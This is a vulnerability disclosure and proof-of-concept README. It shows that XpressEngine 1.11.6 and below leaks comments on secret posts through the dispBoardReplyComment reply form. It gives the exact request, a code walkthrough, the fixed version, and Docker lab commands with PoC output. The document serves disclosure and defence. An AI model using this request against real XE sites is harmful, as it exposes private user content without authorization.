# XE 1.x Board Reply Form → Reading Comments on Secret Posts (PoC)
|item|detail|
|--|--|
| Product | XpressEngine(XE) |
| Version | 1.11.6 or below |
| Platform | PHP web application (OS independent) |
| Tested On | XE 1.4.5.5 + Board EX 0.9.3 / 1.8.34 / 1.11.6 (vulnerable), 1.11.7 (fixed), PHP 5.6.40, MySQL 5.5.62, Docker |
| Date | 2026-12-30 |
| Attack Vector | Network |

A single comment number is enough to read **a comment on someone else's secret post**.

| | Details | Affected versions | Fix |
|---|---|---|---|
| Reply form | `dispBoardReplyComment` prints the comment being replied to without checking whether the requester may read the post it belongs to | core board module 1.11.6 and below, Board EX 0.9.3 | 1.11.7, [`9d463e3`](https://github.com/xpressengine/xe-core/commit/9d463e3b25406877e20a3ab8d52a22b890c277b6) (2026-12-24) |

## How it works

```
GET /index.php?mid=<board>&act=dispBoardReplyComment&comment_srl=<comment number>
```

1. [`dispBoardReplyComment` only checks that the requester may write comments (`write_comment`)](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/board.view.php#L875-L881)
2. [The comment is loaded by `comment_srl` as is](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/board.view.php#L892-L894)
3. [The post the comment belongs to is loaded only to see whether comments are allowed. Whether it is a secret post, or whether the requester may read it, is never checked](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/board.view.php#L906-L912)
4. [The loaded comment is handed to the template](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/board.view.php#L920), and [the reply form skin prints its body](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/skins/default/comment_form.html#L7)
5. Opening the post directly (`document_srl=...`) hides both the body and the comments, but the reply form is a different path and skips that check. Comment numbers come from the sequence shared by posts and comments, so they increment sequentially

The links above are the 1.11.6 code. [Board EX 0.9.3 has the same structure](https://github.com/jaeheeship/bettershop/blob/01fd687bed7f7c5a9bb55763660f05871a3eb114/xe/modules/bodex/bodex.view.php#L668-L700)

[1.11.7](https://github.com/xpressengine/xe-core/commit/9d463e3b25406877e20a3ab8d52a22b890c277b6) shows the form only when the post belongs to this board and the requester may read it.

| Version | Board | Result |
|---|---|---|
| 1.4.5.5 | Board EX 0.9.3 | comment shown |
| 1.8.34 | core | comment shown |
| 1.11.6 | core | comment shown (also without login) |
| 1.11.7 | core | "권한이 없습니다" (no permission) |

## PoC

```bash
docker compose up --build -d
docker compose logs | grep "lab:" # wait until all four lines show "XE installed"

# 1.4.5.5 + Board EX (log in with the user id)
python3 poc.py http://127.0.0.1:8211 --comment-srl 900011 --document-srl 900001 --user attacker --password attacker-password
# 1.8.34 / 1.11.6 / 1.11.7 (log in with the email address)
python3 poc.py http://127.0.0.1:8212 --comment-srl 900011 --document-srl 900001 --user attacker@example.com --password attacker-password
python3 poc.py http://127.0.0.1:8213 --comment-srl 900011 --document-srl 900001 --user attacker@example.com --password attacker-password
python3 poc.py http://127.0.0.1:8214 --comment-srl 900011 --document-srl 900001 --user attacker@example.com --password attacker-password   # fixed
# without login
python3 poc.py http://127.0.0.1:8213 --comment-srl 900011

docker compose down -v
```

Example output (1.11.6):

```
[+] Logged in as attacker@example.com
[*] Opening post 900001 directly does not show this comment
[+] The reply form showed comment 900011:
    LAB-SECRET-COMMENT: confirmed. The temporary code is 7391.
```

Example output (1.11.7):

```
[+] Logged in as attacker@example.com
[-] The comment was not shown: 권한이 없습니다. 돌아가기
```

The lab has a board `qna`, a secret post 900001 written by the member `victim`, a comment 900011 on it, and a member `attacker` with no special rights. All of it is made-up data.

## Warning

Use this only against reproduction environments you have set up yourself or targets you have explicit authorization to test. Using it on someone else's system without permission is illegal.
The reproduction environment is deliberately vulnerable, outdated software, so do not expose it publicly.
